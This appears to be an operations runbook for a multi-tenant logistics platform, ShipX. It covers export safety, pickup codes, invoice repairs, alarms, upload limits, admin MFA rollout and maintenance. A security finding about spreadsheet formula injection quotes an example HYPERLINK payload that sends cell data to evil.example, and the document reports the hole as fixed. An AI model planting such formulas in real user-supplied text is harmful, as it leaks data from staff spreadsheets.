**Closing the way around Front Door (optional, free).** Set `require_front_door = true` and apply: the API then answers 403 to anything that did not come through this Front Door (`/health` stays open for the platform's probes). Before turning it on, make sure every externally configured URL uses the Front Door host: the Paystack webhook, the WhatsApp webhook, and any smoke test in the deploy workflow. It rests on the Front Door id, which is not public but is not a secret either; the stronger lock is Front Door Premium with Private Link (about ten times the monthly base price of Standard), which is not worth it at this size.

**A deactivated user still has access.** They should not: the very next request gets 401. If one does, check Redis for a stale `identity:<user id>` entry (deactivation evicts it; the TTL is 60 s) and that the `tenant_user` row says `deactivated`. A request returning `503 Service Unavailable` with "User status check unavailable" means the lookup failed and the user check failed closed.

**Migration 064** adds the `suppressed` status to `notification_log`. Its downgrade refuses while any suppressed row exists; do not delete those rows, they are the record of why a customer was not messaged.

**Erasing a customer is irreversible at the identity provider (2026-11-16).** `DELETE /v1/customers/{id}` deletes the customer's Cognito/Entra account and replaces their `tenant_user` email and name with placeholders. There is no undo; the row stays, deactivated, for FK integrity. If it returns `502` the provider call failed and nothing was erased; retry.

## Spreadsheet formula injection in exports (2026-11-16)

**Finding (MEDIUM, patch within 2 weeks): customer-typed text can run as a spreadsheet formula.** Anyone can self-register as a customer (`/register/{slug}`) and choose their own name. The single-record exports write that name, and other typed text (goods descriptions, vessel names), into the file as raw text: openpyxl turns an xlsx string that starts with `=` into a formula, and a csv cell that starts with `=`, `+`, `-` or `@` is read as one by Excel (CWE-1236). A customer registering as `=HYPERLINK("https://evil.example/?"&A2,"Click")` therefore plants a formula in any staff export that includes them.

**Fixed (2026-11-16):** the two new list exports (`GET /v1/billing/export`, `GET /v1/containers/export`) write text as text (`services/excel/_tables.py`; tests in `tests/unit/test_list_exports.py`, mutation-checked).

**Closed (2026-11-16, same day):** the older exports are fixed too. `export_billing.py`, `export_manifest.py` and `export_packing_list.py` call `_tables.neutralise_formulas(workbook)` before saving (none of them writes a formula on purpose, so any formula cell is typed-in text), and `service._rows_to_csv` (the customer's "Download invoice" among others) passes each value through `_tables.csv_safe`, which prefixes text that starts with `=`, `+`, `-`, `@`, tab or carriage return with an apostrophe and leaves numbers alone, so a negative balance held as a number is not touched. Tests: `tests/unit/test_export_formula_safety.py` (mutation-checked). The PDF exports are not spreadsheets and are unaffected. A new exporter must use `_tables.build_xlsx` / `build_csv`, or call these two helpers.

## Pickup codes (audit UX-09, 2026-11-16, ADR-008)

**"The warehouse says the pickup code is wrong."** The collector must give the six digit code sent to the customer by SMS and email when the release note was issued. Each wrong try is counted; the error says how many are left.

**"The release note is locked."** Five wrong codes. Office staff (Nigeria staff or tenant admin) open the release note and use **Send new pickup code**; the customer gets a new code, the old one stops working and the note unlocks. Staff are notified in app when a note locks. Nobody at the company can read a code.

**"The customer never got a code."** Check the notification log for `pickup_code_issued` (the code shows as ••••••). A failed one cannot be retried; send a new code from the release note. If the customer has no phone or email on file the note has no code and needs none.

**Dev and staging:** outside production the notification guard only messages contacts on `NOTIFICATION_ALLOWLIST`. With `PICKUP_CODE_PEPPER` set, a test customer must be on the allowlist to receive a code, otherwise a pickup for a note with a code cannot be completed. Local dev has no pepper unless you set one, so no codes are issued.

**Do not rotate `PICKUP_CODE_PEPPER`** without planning: every outstanding code stops verifying and each active note needs a new code. If a note carries a code and the pepper is missing, pickups for it return 503 by design.

**Migration 065** adds three columns to `release_note`. Applied to the local dev database on 2026-11-17 (with 066 and 067); not yet on AWS or Azure.

## Invoices with a negative total (audit BE-07, 2026-11-17, migration 066)

**Background.** Until 2026-11-17 invoice generation subtracted all of a customer's credit from their next invoice, so a customer with more credit than the charge got a negative invoice and lost the difference. New invoices cannot go below zero: the code stops at zero and the table has `ck_billing_total_not_negative`.

**After running migration 066**, check its log. If it says `N invoice(s) have a negative total`, the constraint is active for new and changed rows but not validated, and **those N invoices cannot be updated** until repaired (any update fails the check).

Find them:

```sql
SELECT b.tenant_id, b.id, b.invoice_number, b.customer_id, b.total_ngn, b.amount_paid_ngn, b.status, b.billed_at
  FROM billing b WHERE b.total_ngn < 0 ORDER BY b.billed_at;
```

Each one is a decision about a customer's money, so it is made by the tenant's finance owner, not by a script. The usual repair, per invoice, in one transaction: give the amount below zero back to the customer as credit, then bring the invoice to zero.

```sql
BEGIN;
-- 1. A credit for the amount the invoice is below zero (here 30000.00), already approved.
INSERT INTO refund_request (tenant_id, customer_id, billing_id, amount_ngn, amount_approved_ngn, reason, status,
                            refund_type, customer_choice)
VALUES (:tenant_id, :customer_id, :billing_id, 30000.00, 30000.00,
        'Credit left over from invoice :invoice_number (BE-07 repair)', 'applied_as_credit', 'overpayment',
        'credit_next_shipment');
-- 2. The invoice itself owes nothing.
UPDATE billing SET total_ngn = 0, status = 'paid', updated_at = NOW()
 WHERE tenant_id = :tenant_id AND id = :billing_id AND total_ngn < 0
RETURNING id;
COMMIT;
```

Record each repair in the tenant's audit trail (who decided, the invoice, the amount). When no negative rows remain:

```sql
ALTER TABLE billing VALIDATE CONSTRAINT ck_billing_total_not_negative;
```

**If an update to an invoice fails with `ck_billing_total_not_negative`** in normal running, it is one of those unrepaired rows. No code path can create a new one: `shared.billing_money.adjust_billing` stops at zero.

## A Paystack charge that was not applied (audit BE-08, 2026-11-17)

Since 2026-11-17 a Paystack charge is applied to an invoice only if it is a positive amount in naira. Anything else is acknowledged (200) and logged at WARNING by `services/payment_release/paystack.py`:

```
Ignoring Paystack charge '<id>': currency 'USD' is not NGN
Ignoring Paystack charge '<id>': amount is not positive
```

On the verify path the customer sees "This payment was not made in naira, so it has not been applied to your invoice. Please contact the office." (422 `BR-PAY-VERIFY-002`).

**What to do.** A charge in another currency means the tenant's Paystack account accepts that currency and a checkout was opened in it, or someone sent a crafted event signed with the tenant's key (which means the key has leaked: rotate it in the tenant's Paystack dashboard and `PUT /v1/tenant/config/paystack`). Look the transaction id up in the tenant's Paystack dashboard. If the customer really paid, either refund it in Paystack or record the naira value by hand as a payment (`POST /v1/payments`, method `paystack`, with the Paystack reference) after agreeing the rate with the tenant. Do not change the code to accept it.

## AWS Lambdas pointed at the wrong bucket (found 2026-11-17)

**Severity: HIGH on AWS, before go-live; not applicable on Azure** (Azure sets `BLOB_CONTAINER_NAME`, which the code reads). The Lambda environment set `S3_BUCKET`; the code reads `S3_BUCKET_NAME` and falls back to `logistics-assets`. S3 bucket names are global, so on AWS every presigned upload, download and export pointed at a bucket this deployment does not own: uploads would fail with AccessDenied, or, if that name is ever registered by someone with a permissive policy, land in their bucket. Separately, the 90-day cleanup read `TENANT_DATA_BUCKET`, which nothing set, so it never purged a deleted tenant's files.

**Fixed:** `S3_BUCKET_NAME = var.bucket_name` in `modules/lambda` (`common_env_vars`); cleanup purges the assets bucket unless `TENANT_DATA_BUCKET` overrides it. Contract tests: `TestStorageSettingsReachTheCode`. **To do on the next AWS apply:** confirm one presigned upload lands in `{project}-assets-{env}-{account}`. If an AWS environment ran before this fix, check whether any tenant was purged by cleanup: its files are still in the bucket and must be deleted by hand (`aws s3 rm s3://<bucket>/<tenant_id>/ --recursive`, plus non-current versions).

## Offboarding export failed (audit BE-10, 2026-11-17)

The platform tenant page shows "Every attempt failed" when an export failed 3 times. The job logs `Offboarding export <id> failed for tenant <tenant_id>: <ExceptionType> at <file>:<line>` (no message, by design: it handles every customer's personal data). `tenant_offboarding_export.last_error` holds the same type name.

| Type | Usual cause | Fix |
|---|---|---|
| `InvalidToken`, `ClientError` from KMS | a field cannot be decrypted (key policy, disabled key, or a value written without encryption under a different key) | check the job role has `kms:Decrypt` on `ENCRYPTION_KMS_KEY_ID`; on Azure, the identity's Key Vault access |
| `ClientError` / `HttpResponseError` from storage | the job cannot write to `{tenant_id}/exports/offboarding/` | IAM `offboarding_export` policy; on Azure, the storage connection |
| `MemoryError`, or the Lambda times out | a very large tenant | raise the Lambda memory (`modules/lambda`, `scheduled_configs.offboarding_export`); the archive is built in memory |
| `TypeError: cannot export a …` | a column type the exporter does not know | add it to `_json_value` in `services/scheduled/offboarding_export.py` |

After the fix, press **Queue export** on the tenant page (or `POST /v1/platform/tenants/{id}/offboarding-export`). It runs at the next hour.

## A tenant past 90 days was not deleted

The cleanup logs `Refusing to delete tenant <id>: no offboarding export has completed` and returns it under `refused`. That is the safeguard working: the data has not been handed over. Open the tenant page: queue or fix the export (above), download it, hand it to the tenant; the next 02:00 UTC run deletes the tenant. Tenants offboarded before 2026-11-17 have no export at all and will all be refused until one is queued for each.

## Failure alarms (audit OPS-04, 2026-11-17)

Some failures are caught so a request or a job can carry on. They no longer pass silently: `shared/observability.py` counts each one (`record_failure` / `record_outcome`), and these alarms watch the counts. Every alarm also logs a line with the detail at the catch site: search the logs for the operation name and the time.

| Alarm (AWS: `{project}-{env}-…`; Azure: `{prefix}-…`) | Fires when | What it means | Do this |
|---|---|---|---|
| `invoice-generation-failures` | any in 5 min (Azure: 15 min) | A customer on a cleared container got no invoice because generation raised (not "skipped": missing rates and no-CBM are reported to staff in-app and are not counted). | Find `Failed to generate invoice for customer … on container …` in the tracking/billing logs. Fix the cause (database, rate lookup), then open the container and **Generate missing invoices**. The dashboard's unbilled queue lists who is waiting. |
| `audit-write-failures` | any in 5 min (Azure: 15 min) | An action happened but its audit record (tenant `audit_log` or `platform_audit_log`) was not written. | Find `Failed to write audit record` / platform audit errors. Usually the database: check connections. The actions are not lost, only their record: note the window in the incident log, since the trail has a gap. An offboarding export link is refused outright when its audit record fails. |
| `scheduled-job-step-failures` | any in 1 hour | A scheduled job failed for one tenant or record and moved on: storage fees, reminders, dispute escalation, SLA check, release-note expiry, usage aggregation, data cleanup, offboarding export. | The log line names the job and tenant. Fix and let the next run pick it up (each job is idempotent per day). Storage fees missed for a day are not back-filled: see "storage fee" in this runbook. Offboarding export: "Offboarding export failed". |
| `notification-failure-rate` | > 20 % of sends failed in 15 min, with at least 5 sends | A channel's provider is failing (SMS credit, WhatsApp template, SES), not one bad number. | `notification_log` rows with `status = 'failed'` in the window show which channel and the provider's error. See "Seeing a notification actually send" and the provider sections above. |

Also counted, **not** alarmed: `notification_enqueue` (a message that never reached the queue; it shows in the same logs) and `tenant_deletion_refused` (the cleanup's daily refusal to delete a tenant without an export: expected for tenants offboarded before 2026-11-17 until one is queued).

**Where the numbers are.** AWS: CloudWatch metrics, namespace `ShipX`, metric `Failures` (and `Attempts` for `notification_send`), dimensions `Environment`, `Operation`. Azure: Log Analytics, `ContainerAppConsoleLogs_CL | where Log_s has '"Operation"'`. Azure rules exist only when `alerts_email` is set (Terraform variable; default empty, no cost).

**Checking an alarm end to end (the OPS-04 gate; not yet done anywhere).** In a test environment, force one invoice failure through the real code path: send the billing Lambda a PaymentDue event whose ids are not UUIDs, so the lookup raises and the handler counts it.

```bash
aws lambda invoke --function-name <project>-billing-<env> --cli-binary-format raw-in-base64-out \
  --payload '{"source":"logistics.tracking","detail-type":"PaymentDue","detail":{"tenant_id":"<a test tenant id>","payload":{"customer_id":"not-a-uuid","container_id":"not-a-uuid"}}}' /dev/stdout
```

Within about five minutes `<project>-<env>-invoice-generation-failures` goes to ALARM and the alerts topic emails. Nothing is written: the lookup fails before any insert. On Azure, run the same event through the container: `az containerapp exec … -- python -c "from services.billing.handler import _handle_event; _handle_event({...})"`; the rule evaluates every 15 minutes.

## Upload size is not limited (found 2026-11-17, audit BE-12) — FIXED 2026-11-17 (5 MB)

Every upload (claim, manifest and payment-claim evidence, container documents, packing-list import) is a presigned PUT straight to storage. None carries a size condition: the services' `_MAX_FILE_SIZE` constants (10 MB, 20 MB) were never read, and the browser checks no size either. Anyone allowed to upload (including a customer submitting payment evidence) can store a file of any size in the tenant's prefix, at our storage cost.

Fix (not done; needs a decision on the request shape): the client sends `size_bytes`, the API refuses it above the policy limit, and the URL is signed for exactly that length — on S3 by adding `ContentLength` to the presign `Params` (the browser's `Content-Length` must then match); Azure SAS cannot bind a length, so on Azure check `object_size(key)` when the upload is recorded and delete an oversized object. Five endpoints and their screens change. Until then, a storage lifecycle rule or bucket metric alarm is the only backstop.

**Fixed (owner decision: 5 MB):** every presign request declares `size_bytes`; over 5 MB or missing is refused; on AWS the URL is SigV4 and signs the length and type. Where a file is used (payment claim, imports) its stored size is checked, which is what holds on Azure. ~~Remaining gap on Azure only: claim evidence, manifest evidence and container documents are stored at presign and never re-checked, so an Azure client that ignores its declared size could store a larger file there.~~ **Closed 2026-11-19:** those three are listed only after the client confirms the upload, and the confirm call checks the stored size and deletes an oversized file with its row (migration 069, `shared.uploads.confirm_stored_upload`). An unconfirmed row is never shown; its file, if one landed, stays in storage under the record's prefix and is removed with the tenant's data. Verified locally: no size 422, 6 MB 422 `FILE_TOO_LARGE`, 1 KB accepted, an oversize stored file refused at payment-claim submit.

Related: the declared `Content-Type` binds the upload on AWS only; on Azure (and the local Moto) a PUT with a different type is accepted.

## Invoices priced at an old exchange rate (audit BE-11, 2026-11-17)

Signal: tenant admins get "Invoice priced at an old exchange rate" (`invoice_old_exchange_rate`), or containers report customers not invoiced with `RATE_UNAVAILABLE`. Cause: the Bybit P2P feed (`shared/fx_rate.py`) has been unreachable; `last_known` is the last rate fetched, `RATE_UNAVAILABLE` means none ever was (a new platform with no network to Bybit).

1. Check reachability from the Lambda/container (`fetch_bybit_ngn_rate`); the circuit breaker `bybit_p2p` opens after 5 failures for 60 s.
2. Find affected invoices: `SELECT id, invoice_number, exchange_rate_ngn, exchange_rate_fetched_at FROM billing WHERE exchange_rate_source = 'last_known' AND billed_at > now() - interval '2 days'`.
3. An invoice at a stale rate is a money decision for the tenant (adjust with a misc charge or credit, or leave it); nothing reprices automatically.
4. For `RATE_UNAVAILABLE`, once a rate is fetched, staff use "Generate invoices" on the container.

Tune the notice with `FX_RATE_MAX_AGE_MINUTES` (default 120).

## Encrypted fields that would not decrypt (found and fixed 2026-11-17)

`shared/encryption.py` stores `wrapped data key || Fernet ciphertext`. `decrypt_field` split at the **first** `||`, but the wrapped key is binary (KMS `CiphertextBlob` / Key Vault wrap output) and contains `||` in roughly 1 of every 300 keys, so those values (`pickup_record.id_number`, `refund_request.account_number` / `account_name`) raised on every read. It now splits at the **last** `||` (the Fernet part is base64url and never contains `|`), which also reads every value written before the fix: no data was lost, nothing needs re-encrypting. Found through `test_azure_keyvault_provider.py::test_integrates_with_the_real_fernet_envelope` failing intermittently; `TestAWrappedKeyContainingTheSeparator` pins it. If staff reported an ID number or bank detail that "could not be shown", it was this.

## Lambdas that could not import their own service (found and fixed 2026-11-19)

**Severity: HIGH on AWS, before go-live; not applicable on Azure.** CI zipped `services/` flattened, so handler modules loaded but any `from services.<other> import …` raised `No module named 'services'`. Tracking and claims failed at cold start (every request 502); packing-list approval and the import's customer invites would have failed when reached. The offboarding-export Lambda was also never built or deployed by CI. **Fixed:** zips carry the `services` package as well (`ci.yml`, `scripts/build_lambda_zip.sh`); offboarding export added to the build and deploy lists; guarded by `TestLambdaPackageLayout`. **On the next AWS deploy:** call `GET /v1/containers` and `GET /v1/claims` once and check CloudWatch for `Runtime.ImportModuleError`.

## Cancelling an invoice that used credit (2026-11-19)

Cancelling an invoice now returns the credit it used and reopens the balances it carried over (migration 070). An invoice issued **before** migration 070 that used credit has no record of which credit, so cancel refuses it with `CREDIT_NOT_TRACEABLE`. To cancel one:

1. Find what it used: `SELECT credits_applied_ngn, customer_id FROM billing WHERE id = '<billing>'`, and the customer's credits: `SELECT id, amount_approved_ngn, credit_applied_ngn, status, updated_at FROM refund_request WHERE customer_id = '<customer>' AND customer_choice = 'credit_next_shipment' ORDER BY updated_at`. The audit entry for the invoice's creation (`audit_log`, entity `billing`, action `CREATE`) lists `credits_applied` per refund.
2. Record it, so the normal cancel gives it back: `INSERT INTO billing_credit_application (tenant_id, billing_id, refund_request_id, amount_ngn, created_at) VALUES (…)` for each credit, as the tenant (`SET app.current_tenant_id`).
3. Cancel from the app. Check the credits' `credit_applied_ngn` fell by those amounts.


## Maintenance mode and the 90-day tenant cleanup (2026-11-28)

**Maintenance mode** (Platform settings → General) takes ShipX offline for every tenant. While it is on, every authenticated tenant request, from staff and customers alike, gets a 503 with `error_code: MAINTENANCE_MODE`, and the apps show "ShipX is down for maintenance". Platform admins and impersonation sessions are not blocked. The flag is cached for 5 seconds (`shared/auth._maintenance_cache`, evicted when the setting is saved), so turning it off takes effect at once on the instance that saved it and within 5 seconds elsewhere. ~~There is no schedule or auto-off yet (platform audit Phase 3), so whoever turns it on must turn it off.~~ The switch still has no auto-off, so whoever turns it on must turn it off; for planned work use a scheduled window instead (below, since Phase 3b).

**Offboarded tenant still present after 90 days.** Before migration 075 the cleanup job could not anonymise `platform_audit_log` rows: migration 074 had revoked `UPDATE` from `logistics_app`, so every deletion attempt failed with `permission denied for table platform_audit_log` and rolled back. After deploying 075, tenants past their 90 days are deleted on the job's next daily run; nothing needs re-running by hand. To confirm the function exists: `SELECT has_function_privilege('logistics_app', 'anonymise_platform_audit_for_tenant(uuid)', 'EXECUTE');` should return `t`.

## Platform admin access: directory, re-authentication, approvals (platform audit Phase 1, 2026-11-28)

**Before deploying Phase 1.** Seed the owner so the directory does not fall back to "the first platform admin to sign in becomes the owner": `python3 scripts/platform_admins.py add --email <owner email> --name "<name>" --role owner` (owner DB credential, e.g. inside the VNet / via the migrate task). Their identity-provider account must already be in the `platform_admin` group; the first request binds the row by email.

**"You are not in the platform admin directory" (403 `PLATFORM_ADMIN_NOT_ENROLLED`).** The person is in the `platform_admin` group but has no row. An owner invites them from Platform admins, or seed a row with the script above. `scripts/platform_admins.py list` shows the directory.

**Locked out: no owner can sign in.** With the owner DB credential: `UPDATE platform_user SET role = 'owner', status = 'active' WHERE lower(email) = lower('<email>') RETURNING id;` (the row must have a `subject`, i.e. they have signed in before; otherwise seed an invited owner). The directory cache clears itself within 30 seconds.

**Re-authentication keeps failing.** On Entra, the API log says why: `Step-up sign-in for user <id> did not verify: <ErrorClass>: <message>` (signature, audience, issuer, expiry or `ImmatureSignatureError` for clock skew beyond the 60 s leeway), or `…was made with a different account` (the admin signed in to the pop-up as someone else). Five wrong attempts lock that admin's step-up like a sign-in lockout (`rate_limit.LOGIN_FAILURES`, key `step_up:{subject}`); it clears after the lockout window. On AWS the step-up signs in through the web app client with `USER_PASSWORD_AUTH`, so that flow must stay enabled on the client (`infrastructure/aws/modules/cognito/main.tf`), and `COGNITO_CLIENT_ID` must be set on tenant_management. A user still on a temporary password, or without TOTP set up while the pool requires it, is told to finish setting up their sign-in first.

**An approval is stuck.** `SELECT id, action, status, requested_at, expires_at, execute_after, error FROM platform_approval WHERE status IN ('pending', 'scheduled', 'approved') ORDER BY requested_at;` `pending` past `expires_at` is moved to `expired` by the 15-minute `platform_approvals` job; `scheduled` past `execute_after` is run by it. `approved` for more than a minute means the process died mid-run: check the action's own effect (the tenant's status, the setting), then set the row to `executed` or `failed` with `RETURNING id`. `failed` rows carry the error; the action did not complete, and can be requested again.

### Rolling out MFA for platform admins (platform audit Phase 1b)

AWS, in this order, so nobody is locked out:

1. Deploy with `platform_mfa_required = false` in the environment's tfvars. This creates the platform pool, its client and the `/v1/platform/*` authorizer. **From this deploy on, `/v1/platform/*` accepts only platform-pool tokens at API Gateway**, so do steps 2–3 straight away.
2. Set the frontend secrets `VITE_COGNITO_PLATFORM_USER_POOL_ID` / `VITE_COGNITO_PLATFORM_CLIENT_ID` from `terraform output cognito_platform_user_pool_id` / `cognito_platform_client_id`, and redeploy the SPA.
3. `COGNITO_PLATFORM_USER_POOL_ID=… COGNITO_USER_POOL_ID=… AWS_REGION=… python3 scripts/platform_admins.py move-to-platform-pool --dry-run`, then without `--dry-run`. Each admin receives a temporary password and signs in at `/login?platform=1`, setting a new password and an authenticator app.
4. Set `platform_mfa_required = true` (the default) and deploy. The backend now refuses any platform request not from the platform pool (403 `PLATFORM_MFA_REQUIRED`).
5. Optionally re-run the move with `--disable-old` to disable the admins' tenant-pool accounts.

**An admin lost their authenticator.** In the platform pool: `aws cognito-idp admin-set-user-mfa-preference --user-pool-id <platform pool> --username <email> --software-token-mfa-settings Enabled=false,PreferredMfa=false`, then `admin-reset-user-password`. Their next sign-in sets up a new authenticator (the pool requires MFA, so it asks again). Record why in the platform audit trail by hand.

**Entra.** Create the Conditional Access policy first (`infrastructure/azure/SETUP.md` §6), sign in once as a platform admin and check the ID token carries `amr` with `mfa` (or set `entra_platform_mfa_acr` to the authentication context id it carries in `acrs`), then set `platform_mfa_required = true`. Turning it on before the policy locks every platform admin out with 403 `PLATFORM_MFA_REQUIRED`; set it back to `false` to recover.

### Daily tenant metrics and job history (platform audit Phase 1c)

**After deploying migration 078**, fill history once: `python3 scripts/backfill_tenant_metrics.py --days 90` (where the database is reachable). The hourly usage job keeps yesterday and today current after that.

**Did a job run, and how did it go?** `SELECT job, started_at, finished_at - started_at AS took, status, items_processed, failures, error_summary FROM job_run WHERE job = 'data_cleanup' ORDER BY started_at DESC LIMIT 10;` (PLATFORM scope). A row stuck at `running` means the process died mid-run; the next run opens its own row. `error_summary` is only the exception class: the message is in the job's logs at the same time.

### Suspensions, notes and contacts (platform audit Phase 2b, 2026-11-29)

**A scheduled suspension did not take hold.** It is applied by the 15-minute `platform_approvals` job, so allow up to 15 minutes after its time. Then: `SELECT status, effective_at, started_at, end_reason FROM tenant_suspension WHERE tenant_id = '<id>' ORDER BY requested_at DESC LIMIT 5;` (PLATFORM scope). Still `scheduled` past its time: look at the job's last run (`SELECT * FROM job_run WHERE job = 'platform_approvals' ORDER BY started_at DESC LIMIT 3;` and `result->>'suspensions_failed'`), and its logs at that time ("Scheduled suspension … could not be applied", exception class only). `cancelled` with `end_reason = 'tenant_not_active'`: the tenant was no longer active when it came due (lifted, offboarded), which is correct.

**Suspend now instead of waiting.** Cancel the scheduled one from Tenant 360 (or `DELETE /v1/platform/tenants/{id}/suspension`), then suspend with "Now". A tenant holds at most one open suspension, so a second request is refused until then.

**The tenant says nobody told them.** The notices go to the tenant's active admins by email (`shared/platform_mail.py`, subject to the non-production allowlist) and to the tenant record's primary contact through the `tenant_suspended` template, unless the admin who suspended turned notices off: `SELECT notify_tenant FROM tenant_suspension WHERE id = '<id>';`. The email names the category, never the internal reason.

**Webhook-failure emails and admin digests (fixed 2026-11-29).** Before this date neither reached a tenant admin (the admin query failed and was swallowed). Nothing to backfill: the in-app bell notification for webhook failures was unaffected.

### A locked-out tenant admin (platform audit Phase 2c, 2026-11-29)

**They lost the invite, or forgot the password.** Tenant 360 → Users & access → the admin's "Recovery actions" menu → Resend invite or Send password reset, with the ticket number as the reason. It works only for tenant admins with an active account; ask the tenant's admin to help any other staff member. A resend only succeeds while the account still has its temporary password; once they have signed in, use the password reset.

**A lost or stolen device.** "Sign out everywhere" ends every session at once; they can sign in again straight away, so reset the password too if the device may know it.

**The only admin has left the company.** "Transfer admin rights": pick the new admin (an active staff member; invite them as staff first if needed), the departing admin under "Take admin rights from", and leave "Also deactivate" on. A second platform admin approves it in Approvals; it then runs, granting first and then removing. Check `platform_audit_log` for `TENANT_ADMIN_TRANSFERRED` and the tenant's `audit_log` for the `UPDATE` / `STATUS_CHANGE` rows with `actor_role = 'platform_admin'`. If the run failed part-way (the approval shows `failed`), the new admin may already have the rights while the previous one still does: check the users list and request the transfer again with only the previous admin to remove.

### Platform Operations: status, jobs, delivery, gateway tests (platform audit Phase 3a, 2026-11-29)

**Where to look first in an incident.** Platform console → Operations → System status. It re-reads every minute. "ShipX checks" (database round trip, cache ping, failed or late jobs) are always there; the API, database, cache and queue groups come from CloudWatch or Azure Monitor over the last 15 minutes. A "Cloud metrics unavailable" notice means the read failed (on AWS: the NAT gateway, or the `tenant_management_operations` IAM policy; on Azure: the `Monitoring Reader` assignment, which needs `grant_operations_roles = true`). Dead letters above zero are a warning, 10 or more critical: inspect the queue's DLQ.

**Re-running data cleanup.** Operations → Scheduled jobs → Data cleanup → Run now, with a reason; a second owner or admin approves under Approvals. The run is queued, then starts in the job's own Lambda (AWS) or Container App Job (Azure) and shows as Manual in its history. It is refused while a run is queued or running. If the start fails the queued run is closed as failed with the reason (`Could not start the job (AccessDeniedException)` usually means the invoke permission or, on Azure, the job-starter role is missing).

**Testing a provider.** Settings → Notification providers → Send test, to your own number or inbox, never a customer's. It sends through the provider that really delivers the channel, with the deployment's keys, and shows the provider's answer: an HTTP 401 from Africa's Talking or Meta's "Invalid OAuth access token" means the key in the deployment is wrong. Outside production only allow-listed recipients get the message. **The keys entered on that page are not used to send** (a known gap): to change a key, change the deployment's variable and redeploy.

**First deploy of this change — two jobs start for the first time.** `webhook_retry` (every 5 minutes) and `scheduled_reports` (daily 07:00 UTC) never ran on either cloud before. On the first runs: every `webhook_delivery` row still `retrying` with a past `next_retry_at` is redelivered (50 per run), possibly days late; every enabled `scheduled_report` that was never sent goes out. Before deploying, check `SELECT count(*), min(next_retry_at) FROM webhook_delivery WHERE status = 'retrying'` and decide whether to mark stale ones `exhausted`; check `SELECT count(*) FROM scheduled_report WHERE enabled AND last_sent_at IS NULL`.

**The API 5xx alarm can now fire.** It watched the REST API metric `5XXError`, which this HTTP API never publishes; it now watches `5xx`. Expect it to fire for real error spikes from the first deploy.

### Planned maintenance: windows, read-only mode, announcements (platform audit Phase 3b, 2026-11-29)

**Planned work.** Operations → Maintenance → Schedule maintenance. Choose **read-only** unless writes must stop entirely: staff and customers can still view everything, and every change is refused with "ShipX is read-only…" until the end. **Full stop** shows every tenant user the maintenance screen. A second owner or admin approves under Approvals. Tenant admins get the notice in the app and by email `notice_hours` before (the 15-minute job sends it, so allow up to 15 minutes). The window starts and ends by itself, within a few seconds of its times; the apps' screens recover on their own.
**Running over or finishing early.** End now ends it at once. To extend, schedule a new window starting at the old end (they may touch but not overlap). Cancel removes an upcoming one and withdraws its notice.
**Unplanned outage.** The emergency switch under Settings → General is unchanged: a full stop with no end.
**Telling tenants something.** Operations → Announcements → New announcement, to every tenant, some plans or chosen tenants, optionally emailed (once, within 15 minutes). Withdraw takes it out of the apps; sent emails stay sent.
**Checks if something looks wrong.** `SELECT id, starts_at, ends_at, mode, status FROM maintenance_window WHERE status = 'scheduled' AND ends_at > NOW();` shows what is in force or coming. A window that will not start: a cancelled row, or the 5-second cache (wait). Emails not sent: `platform_announcement.emailed_at` set with `emailed_count = 0` means nobody was on the non-production allowlist, or no tenant matched.

### Support sessions and the lookup (platform audit Phase 3c, 2026-11-29)

**Who is inside a tenant right now?** Support → Support sessions. Each live session shows who opened it, why (and the ticket) and when it expires. **End session** works for any platform admin and takes effect on the impersonating admin's next request (within 10 seconds on other instances). Every start and end is in the platform audit log with names. Tenants do not see these in their own activity log (decision D5); the terms of service cover it.
**A session that seems not to end.** Check `SELECT ended_at, end_reason FROM impersonation_session WHERE id = '<id>'`; if ended, the token is refused from the next request. A 503 "Could not verify the support session" means the database check failed: the request was refused on purpose.
**"Which company is this customer with?"** Support → Lookup with the exact email, tracking code, invoice number or release-note reference. You get the tenant and the kind of record only. Support role or above; 60 an hour each.
**Still open:** impersonation does not yet pass the AWS API Gateway JWT authorizer (open infrastructure decision #3 above).

### Plans, subscriptions and invoices (platform audit Phase 4a, 2026-12-01)

**Changing a price.** Plans → Edit plan, new price, type the tier; a second owner or admin approves under Approvals. New tenants (and tenants whose plan you change) get the new price; everyone else stays on their version until you press **Move N to current**, which you should do only after telling them. Limits, name, description and features change at once for the current version's tenants.
**Recording an invoice.** Tenant → Subscription → Record invoice, after sending it from the accounting system, in the currency actually billed. Mark it paid when the money arrives (with the bank reference); void one recorded by mistake. The tenant sees issued, overdue and paid invoices on its Plan page.
**Revenue looks wrong.** MRR counts every active subscription of a tenant that is not offboarded, at its version's list price (an annual price as a twelfth). A tenant missing from it has no subscription: the hourly usage job adds one, or check `SELECT * FROM tenant_subscription WHERE tenant_id = '<id>'`. Invoices are deleted with the tenant 90 days after offboarding: keep the accounting copy.

### Trials and overdue invoices (platform audit Phase 4b, 2026-12-01)

**Deploy.** The new hourly job `subscription_billing` (AWS Lambda `logistics-subscription-billing-{env}`, rule `cron(50 * * * ? *)`; Azure job `subscription_billing`) starts with migration 091. On its first run every invoice already past due gets its latest reminder at once (one email per invoice, not three), and any invoice already 21 days late is proposed for suspension only 7 days after that. Check Revenue → Past due before deploying and mark paid anything already settled, so no tenant is chased for an invoice it has paid.
**A trial.** Onboard tenant → "Start with a free trial" (length from Settings → General → default trial days). The admins get reminders 7 days and 1 day before the end; at the end the tenant is suspended ("Trial ended"), with its data kept. Tenant → Subscription → **Convert to paid** (billing starts that day) or **Extend trial** / **Restart trial** (new date, reason); both lift that suspension and no other.
**An overdue invoice.** Reminders go at 1, 7 and 14 days late (the last warns of suspension). At 21 days ShipX proposes "Suspend … for non-payment" on Approvals; nothing happens unless an admin approves it, and then the suspension starts 3 days later (the tenant's admins are told the date). Reject it if the tenant has promised to pay; it is not proposed again for that invoice, but you can propose it yourself from the tenant's Subscription tab. Marking the invoice paid withdraws an open proposal and cancels a scheduled suspension; a suspension already in force has to be lifted by hand (Tenant 360 header).
**Nothing was sent.** Operations → Scheduled jobs → Trials and dunning: its last run's counts (`trial_reminders`, `invoice_reminders`, `suspensions_proposed`, failures). A tenant with no active admin email and no primary contact email gets nothing; the audit log still records the reminder (`TRIAL_REMINDER_SENT`, `SUBSCRIPTION_INVOICE_REMINDER_SENT`, with `emails_sent`).

### Limit overrides and feature flags (platform audit Phase 4c, 2026-12-01)

**Deploy (migration 092).** Every per-tenant limit override that was a setting becomes a register entry with the reason "Set before overrides needed a reason…" and an **end 90 days from the migration**. Open Plans → Limit overrides after deploying and, for each one that should stay, add it again on the tenant's Usage & limits tab with a real reason and end date; the rest will lapse by themselves.
